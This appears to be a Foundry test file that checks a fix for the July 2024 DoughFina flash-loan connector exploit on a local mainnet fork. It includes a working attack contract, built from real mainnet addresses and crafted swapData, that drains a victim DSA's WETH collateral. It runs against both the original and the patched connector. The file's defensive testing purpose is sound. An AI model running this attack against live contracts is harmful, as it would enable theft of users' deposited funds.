// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the DoughFina (July 2024) connector exploit.
//
// The fix (patch/fix.diff): ConnectorDeleverageParaswap.flashloanReq() reverts with
// CustomError("DSA not found") unless msg.sender is a DSA registered in DoughIndex
// (getOwnerOfDoughDsa(msg.sender) != address(0)). The intended path
// (deleverage automation -> DSA.doughCall(22) -> delegateDoughCall -> flashloanReq) has
// msg.sender = the DSA and still works; an outside contract can no longer start the
// flash loan whose callback runs its swapData as arbitrary calls.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-07-DoughFina_exp --match-path test/DoughFina_patch.sol -vv

error CustomError(string errorMsg);

interface IERC20P {
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function transferFrom(address from, address to, uint256 value) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
}

interface IAavePoolP {
    function repay(address asset, uint256 amount, uint256 interestRateMode, address onBehalfOf)
        external
        returns (uint256);
}

interface IConnectorP {
    function flashloanReq(
        bool _opt,
        address[] memory debtTokens,
        uint256[] memory debtAmounts,
        uint256[] memory debtRateMode,
        address[] memory collateralTokens,
        uint256[] memory collateralAmounts,
        bytes[] memory swapData
    ) external;
    function doughIndex() external view returns (address);
}

interface IDoughIndexP {
    function getOwnerOfDoughDsa(address dsaAddress) external view returns (address);
    function getDoughConnector(uint256 connectorId) external view returns (address);
}

IERC20P constant USDC = IERC20P(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20P constant WETH = IERC20P(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20P constant A_WETH = IERC20P(0x4d5F47FA6A74757f35C14fD3a6Ef8E3C9BC514E8); // Aave V3 aEthWETH
IERC20P constant A_USDC = IERC20P(0x98C23E9d8f34FEFb1B7BD6a91B7FF122F4e16F5c); // Aave V3 aEthUSDC
IERC20P constant VAR_DEBT_USDC = IERC20P(0x72E95b8931767C79bA4EeE721354d6E99a61D004); // Aave V3 variableDebtEthUSDC
IAavePoolP constant AAVE = IAavePoolP(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
IConnectorP constant CONNECTOR = IConnectorP(0x9f54e8eAa9658316Bb8006E03FFF1cb191AafBE6);
address constant VICTIM_DSA = 0x534a3bb1eCB886cE9E7632e33D97BF22f838d085;
uint256 constant STOLEN = 596_744_648_055_377_423_623;
address constant DSA_OWNER = 0x99eA9905e8d26E8078eA34384B2F749f962f0950; // victim DSA's dsaOwner()

/// The DeFiHackLabs attack from test/DoughFina_exp.sol (same as the Playground's
/// synthetic DoughFinaDrain), moved into its own contract so it can run against both
/// versions of the connector.
contract DoughAttacker {
    function run() external {
        USDC.approve(address(AAVE), type(uint256).max);
        AAVE.repay(address(USDC), 938_566_826_811, 2, VICTIM_DSA);
        USDC.transfer(address(CONNECTOR), 6_000_000);
        address[] memory debtTokens = new address[](1);
        debtTokens[0] = address(USDC);
        uint256[] memory debtAmounts = new uint256[](1);
        debtAmounts[0] = 5_000_000;
        uint256[] memory debtRateMode = new uint256[](1);
        debtRateMode[0] = 0;
        address[] memory collateralTokens = new address[](0);
        uint256[] memory collateralAmounts = new uint256[](0);
        bytes[] memory swapData = new bytes[](2);
        swapData[0] = abi.encode(
            address(USDC),
            address(USDC),
            type(uint128).max,
            type(uint128).max,
            VICTIM_DSA,
            VICTIM_DSA,
            abi.encodeWithSelector(bytes4(0x75b4b22d), 22, address(USDC), 5_000_000, address(WETH), STOLEN, 2)
        );
        swapData[1] = abi.encode(
            address(USDC),
            address(USDC),
            type(uint128).max,
            type(uint128).max,
            address(WETH),
            address(AAVE),
            abi.encodeWithSelector(bytes4(0x23b872dd), VICTIM_DSA, address(this), STOLEN)
        );
        CONNECTOR.flashloanReq(false, debtTokens, debtAmounts, debtRateMode, collateralTokens, collateralAmounts, swapData);
    }

    function executeAction(uint256, address, uint256, address, uint256, uint256) external payable {}
    receive() external payable {}
}

/// Stand-in for the ParaSwap router in the honest deleverage: pulls `srcAmount` WETH
/// from the caller (the connector approved it as tokenTransferProxy) and pays out a
/// fixed `destAmount` USDC.
contract MockSwapper {
    function swap(uint256 srcAmount, uint256 destAmount) external {
        WETH.transferFrom(msg.sender, address(this), srcAmount);
        USDC.transfer(msg.sender, destAmount);
    }
}

contract DoughFinaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x9f54e8eaa9658316bb8006e03fff1cb191aafbe6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_288_622);
        vm.label(address(CONNECTOR), "ConnectorDeleverageParaswap");
        vm.label(VICTIM_DSA, "VictimDoughDsa");
    }

    function _applyPatch() internal {
        vm.etch(address(CONNECTOR), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (DoughAttacker attacker) {
        attacker = new DoughAttacker{salt: bytes32(uint256(0xd0))}();
        deal(address(USDC), address(attacker), 80_000_000 ether); // as in the PoC
    }

    /// Control: on the original connector the attacker walks off with the DSA's WETH.
    function test_vulnerable_exploitDrainsDsaCollateral() public {
        DoughAttacker attacker = _newAttacker();
        uint256 collBefore = A_WETH.balanceOf(VICTIM_DSA);
        attacker.run();
        emit log_named_decimal_uint("vulnerable: victim aWETH before", collBefore, 18);
        emit log_named_decimal_uint("vulnerable: victim aWETH after", A_WETH.balanceOf(VICTIM_DSA), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertEq(WETH.balanceOf(address(attacker)), STOLEN, "attacker holds the DSA's collateral");
        assertLt(A_WETH.balanceOf(VICTIM_DSA), collBefore - STOLEN + 1, "collateral left the DSA");
    }

    /// The patched connector: the same attack reverts and the DSA keeps its position.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        DoughAttacker attacker = _newAttacker();
        uint256 collBefore = A_WETH.balanceOf(VICTIM_DSA);
        uint256 debtBefore = VAR_DEBT_USDC.balanceOf(VICTIM_DSA);
        assertEq(IDoughIndexP(CONNECTOR.doughIndex()).getOwnerOfDoughDsa(address(attacker)), address(0));

        vm.expectRevert(abi.encodeWithSelector(CustomError.selector, "DSA not found"));
        attacker.run();

        emit log_named_decimal_uint("patched: victim aWETH before", collBefore, 18);
        emit log_named_decimal_uint("patched: victim aWETH after", A_WETH.balanceOf(VICTIM_DSA), 18);
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(A_WETH.balanceOf(VICTIM_DSA), collBefore, "DSA keeps its collateral");
        assertEq(VAR_DEBT_USDC.balanceOf(VICTIM_DSA), debtBefore, "DSA debt untouched");
        assertGe(collBefore, STOLEN, "the collateral at stake");
    }

    /// The patched connector still deleverages a registered DSA. In the intended path
    /// (deleverage automation -> DSA.doughCall(22) -> delegateDoughCall ->
    /// deloopDebtPositions) the DSA itself calls flashloanReq with the arrays that
    /// extractDeloopFromSwapData derives from the swapData. That outer step reads the
    /// Aave data provider, whose code is not in this PoC's sparse anvil_state.json, so
    /// the test makes the same call from the DSA directly: flash loan -> repay all of
    /// the DSA's USDC debt -> withdraw part of its WETH collateral -> swap it to USDC ->
    /// repay the flash loan -> supply the leftover USDC back to the DSA. (A full debt
    /// repayment keeps Aave from pricing the position on withdraw; the Aave oracle is
    /// not in the snapshot either.)
    function test_patched_registeredDsaCanStillDeleverage() public {
        _applyPatch();
        IDoughIndexP index = IDoughIndexP(CONNECTOR.doughIndex());
        assertEq(index.getDoughConnector(22), address(CONNECTOR));
        // anvil_state.json only holds the storage the attack touched, so the victim's
        // DoughIndex registry entry (mapping at slot 18) is missing from the snapshot.
        // Restore the mainnet value at block 20,288,622: owner 0x99eA...0950.
        vm.store(address(index), keccak256(abi.encode(VICTIM_DSA, uint256(18))), bytes32(uint256(uint160(DSA_OWNER))));
        assertEq(index.getOwnerOfDoughDsa(VICTIM_DSA), DSA_OWNER, "victim is a registered DSA");

        uint256 collBefore = A_WETH.balanceOf(VICTIM_DSA);
        uint256 debtBefore = VAR_DEBT_USDC.balanceOf(VICTIM_DSA);
        uint256 aUsdcBefore = A_USDC.balanceOf(VICTIM_DSA);

        MockSwapper swapper = new MockSwapper();
        uint256 srcAmount = 330 ether; // WETH collateral to sell
        uint256 destAmount = debtBefore * 1000 / 999 + 1e6; // USDC received, so the flash loan covers the whole debt
        deal(address(USDC), address(swapper), destAmount);

        bytes[] memory swapData = new bytes[](1);
        swapData[0] = abi.encode(
            address(WETH),
            address(USDC),
            srcAmount,
            destAmount,
            address(swapper),
            address(swapper),
            abi.encodeCall(MockSwapper.swap, (srcAmount, destAmount))
        );
        // What extractDeloopFromSwapData() computes from that swapData (opt = false).
        address[] memory debtTokens = new address[](1);
        debtTokens[0] = address(USDC);
        uint256[] memory debtAmounts = new uint256[](1);
        debtAmounts[0] = destAmount - destAmount / 1000; // >= the DSA's USDC debt
        uint256[] memory debtRateMode = new uint256[](1);
        address[] memory collateralTokens = new address[](1);
        collateralTokens[0] = address(WETH);
        uint256[] memory collateralAmounts = new uint256[](1);
        collateralAmounts[0] = srcAmount;

        vm.prank(VICTIM_DSA);
        CONNECTOR.flashloanReq(false, debtTokens, debtAmounts, debtRateMode, collateralTokens, collateralAmounts, swapData);

        uint256 collAfter = A_WETH.balanceOf(VICTIM_DSA);
        uint256 debtAfter = VAR_DEBT_USDC.balanceOf(VICTIM_DSA);
        emit log_named_decimal_uint("deleverage: DSA aWETH before", collBefore, 18);
        emit log_named_decimal_uint("deleverage: DSA aWETH after", collAfter, 18);
        emit log_named_decimal_uint("deleverage: DSA USDC debt before", debtBefore, 6);
        emit log_named_decimal_uint("deleverage: DSA USDC debt after", debtAfter, 6);
        emit log_named_decimal_uint("deleverage: leftover USDC supplied to DSA", A_USDC.balanceOf(VICTIM_DSA) - aUsdcBefore, 6);

        assertGt(debtBefore, 900_000e6, "the DSA had ~938k USDC of debt");
        assertEq(debtAfter, 0, "all USDC debt repaid");
        assertApproxEqAbs(collBefore - collAfter, srcAmount, 2, "330 WETH of collateral sold, the rest stays");
        assertGt(A_USDC.balanceOf(VICTIM_DSA), aUsdcBefore, "leftover USDC supplied back to the DSA");
        assertEq(WETH.balanceOf(address(swapper)), srcAmount, "swap executed");
        assertEq(USDC.balanceOf(address(swapper)), 0, "swap paid out");
    }
}
